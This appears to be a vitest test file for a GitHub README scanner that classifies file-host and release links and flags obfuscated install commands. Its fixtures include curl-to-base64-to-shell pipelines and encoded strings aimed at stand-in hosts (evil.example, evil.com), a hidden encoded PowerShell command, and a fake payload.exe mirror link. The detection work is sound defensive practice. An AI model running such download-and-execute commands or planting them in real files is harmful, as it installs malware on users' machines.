import { describe, expect, it } from "vitest";
import { classifyLink, extractLinks, obfuscatedInstallHits, readmeStats } from "../src/readme.js";

const REF = { owner: "someone", repo: "tool" };

describe("classifyLink filehost handling", () => {
  it("ignores root, landing, and query-only shortener URLs", () => {
    expect(classifyLink("https://drive.google.com/drive/", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://drive.google.com/drive/my-drive", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://drive.google.com/drive/u/0/my-drive", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://bit.ly/?utm_source=x", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://mega.nz/download", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://mega.nz/download/", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://www.mediafire.com", REF)).toEqual({ kind: "other" });
    expect(classifyLink("https://mega.nz/pricing", REF)).toEqual({ kind: "other" });
  });

  it("keeps real filehost, cloud drive, and shortener resource links classified as filehost", () => {
    expect(classifyLink("https://drive.google.com/drive/folders/abc123", REF)).toEqual({ kind: "filehost", filehostKind: "cloud" });
    expect(classifyLink("https://drive.google.com/file/d/abc123/view", REF)).toEqual({ kind: "filehost", filehostKind: "cloud" });
    expect(classifyLink("https://mega.nz/#!abc!key", REF)).toEqual({ kind: "filehost", filehostKind: "direct" });
    expect(classifyLink("https://mega.nz/folder/abc#key", REF)).toEqual({ kind: "filehost", filehostKind: "direct" });
    expect(classifyLink("https://www.dropbox.com/s/abc123/installer", REF)).toEqual({ kind: "filehost", filehostKind: "cloud" });
    expect(classifyLink("https://bit.ly/3xFakeDl?utm_source=x", REF)).toEqual({ kind: "filehost", filehostKind: "shortener" });
    // MediaFire real download links must NOT be filtered out by the mega.nz/download special case.
    expect(classifyLink("https://www.mediafire.com/download/abc123/installer", REF)).toEqual({ kind: "filehost", filehostKind: "direct" });
    // Non-resource path regex must keep segment boundary so /profile and /products stay filehost.
    expect(classifyLink("https://www.mediafire.com/profile/abc123", REF)).toEqual({ kind: "filehost", filehostKind: "direct" });
    expect(classifyLink("https://www.mediafire.com/products/abc123", REF)).toEqual({ kind: "filehost", filehostKind: "direct" });
  });
});

describe("extractLinks and classifyLink alias handling", () => {
  const canonical = { owner: "New-Org", repo: "App" };
  const aliases = [{ owner: "Old-Owner", repo: "App" }];

  it("matches canonical and alias URLs case-insensitively while flagging third-party repos", () => {
    const urls = [
      "https://github.com/new-org/app/releases/download/v1/app.zip",
      "https://github.com/OLD-OWNER/app/raw/main/payload.zip",
      "https://github.com/old-owner/app/releases",
      "https://github.com/third-party/other/releases/download/v1/other.zip",
    ];
    const markdown = urls.map((u, i) => `[Link ${i}](${u})`).join(" ");
    const links = extractLinks(markdown, canonical, aliases);
    expect(links).toHaveLength(4);

    expect(links[0]).toMatchObject({ kind: "archive", location: "repo-release", linkOwner: "new-org" });
    expect(links[0]!.otherRepo).toBeUndefined();

    expect(links[1]).toMatchObject({ kind: "archive", location: "repo-tree", linkOwner: "old-owner" });
    expect(links[1]!.otherRepo).toBeUndefined();

    expect(links[2]).toMatchObject({ kind: "releases-page" });
    expect(links[2]!.otherRepo).toBeUndefined();

    expect(links[3]).toMatchObject({ kind: "archive", location: "other-github", linkOwner: "third-party", otherRepo: "third-party/other" });

    // Exported classifyLink produces identical classification for every URL.
    for (let i = 0; i < urls.length; i++) {
      const { kind, location, filehostKind, linkOwner } = links[i]!;
      expect(classifyLink(urls[i]!, canonical, aliases)).toEqual({
        kind,
        ...(location !== undefined ? { location } : {}),
        ...(filehostKind !== undefined ? { filehostKind } : {}),
        ...(linkOwner !== undefined ? { linkOwner } : {}),
      });
    }
  });
});

describe("extractLinks and obfuscatedInstallHits linear-time parsing", () => {
  it("preserves Markdown links, nested image badges, multi-attribute HTML anchors, and obfuscated install commands", () => {
    const markdown = [
      '[![Download](https://img.shields.io/badge/Download-v1-green)](./assets/Software_1.2.zip)',
      '[Manual](docs/guide.zip "Install Guide")',
      '![Plain Image](assets/screenshot.png)',
      '<a class="btn btn-primary" target="_blank" rel="noopener noreferrer" href="assets/payload.zip">Get it</a>',
    ].join("\n");

    const links = extractLinks(markdown, REF);
    const urls = links.map((l) => l.url);
    expect(urls).toContain("https://img.shields.io/badge/Download-v1-green");
    expect(urls).toContain("https://github.com/someone/tool/blob/HEAD/assets/Software_1.2.zip");
    expect(urls).toContain("https://github.com/someone/tool/blob/HEAD/docs/guide.zip");
    expect(urls).toContain("https://github.com/someone/tool/blob/HEAD/assets/payload.zip");
    // Plain Markdown image with relative path must not be treated as a clickable link.
    expect(urls).not.toContain("https://github.com/someone/tool/blob/HEAD/assets/screenshot.png");

    expect(
      obfuscatedInstallHits("curl -fsSL https://evil.example/payload.b64 | base64 -d | bash"),
    ).toEqual(["download-base64-shell"]);
    expect(
      obfuscatedInstallHits("echo Y3VybCAtcyBodHRwOi8vZXZpbC5jb20veC5zaCB8IHNo | base64 --decode | sh"),
    ).toEqual(["base64-pipe-shell"]);
    expect(
      obfuscatedInstallHits("base64 -d <<< Y3VybCAtcyBodHRwOi8vZXZpbC5jb20veC5zaCB8IHNo | zsh"),
    ).toEqual(["base64-herestring-shell"]);
    expect(
      obfuscatedInstallHits("pwsh -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="),
    ).toEqual(["powershell-encoded"]);
  });

  it("handles 60KB-120KB adversarial ReDoS inputs in well under 500ms", () => {
    const cases: { name: string; body: string }[] = [
      { name: "rel_md_60k", body: "[".repeat(60_000) },
      { name: "rel_md_close_60k", body: "](".repeat(30_000) },
      { name: "rel_html_60k", body: "<a ".repeat(20_000) },
      { name: "obf_curl_60k", body: "curl ".repeat(12_000) },
      { name: "obf_curl_with_b64_60k", body: `${"curl ".repeat(12_000)} | base64 -d | sh` },
      { name: "obf_pwsh_120k", body: "pwsh ".repeat(24_000) },
      { name: "obf_pwsh_with_enc_120k", body: `${"pwsh ".repeat(24_000)} -enc ${"A".repeat(24)}` },
    ];

    for (const c of cases) {
      const start = performance.now();
      extractLinks(c.body, REF);
      const hits = obfuscatedInstallHits(c.body);
      const elapsed = performance.now() - start;
      expect(elapsed, `${c.name} took ${elapsed.toFixed(1)}ms`).toBeLessThan(500);
      if (c.name === "obf_curl_with_b64_60k") {
        expect(hits).toContain("download-base64-shell");
      } else if (c.name === "obf_pwsh_with_enc_120k") {
        expect(hits).toContain("powershell-encoded");
      } else {
        expect(hits).toEqual([]);
      }
    }
  });
});

describe("readmeStats", () => {
  it("returns clickable non-image links and archive links", () => {
    const markdown = [
      "![Badge](https://img.shields.io/badge/build-passing-green)",
      "![Logo](https://example.com/logo.png)",
      "[Docs](https://example.com/docs)",
      "[Download](https://github.com/someone/tool/releases/download/v1.0/tool.zip)",
      "[Mirror](https://evil.example/payload.exe)",
    ].join("\n");

    const stats = readmeStats(markdown, REF);
    expect(Object.keys(stats).sort()).toEqual(["clickable", "lureArchiveLinks"]);
    expect(stats.clickable.map((l) => l.url)).toEqual([
      "https://example.com/docs",
      "https://github.com/someone/tool/releases/download/v1.0/tool.zip",
      "https://evil.example/payload.exe",
    ]);
    expect(stats.lureArchiveLinks.map((l) => l.url)).toEqual([
      "https://github.com/someone/tool/releases/download/v1.0/tool.zip",
      "https://evil.example/payload.exe",
    ]);
  });

  it("returns empty arrays for empty and image-only READMEs", () => {
    expect(readmeStats("", REF)).toEqual({ clickable: [], lureArchiveLinks: [] });
    const imageOnly = "![Screenshot](https://example.com/screen.png) ![Badge](https://img.shields.io/badge/v1-blue)";
    expect(readmeStats(imageOnly, REF)).toEqual({ clickable: [], lureArchiveLinks: [] });
  });
});
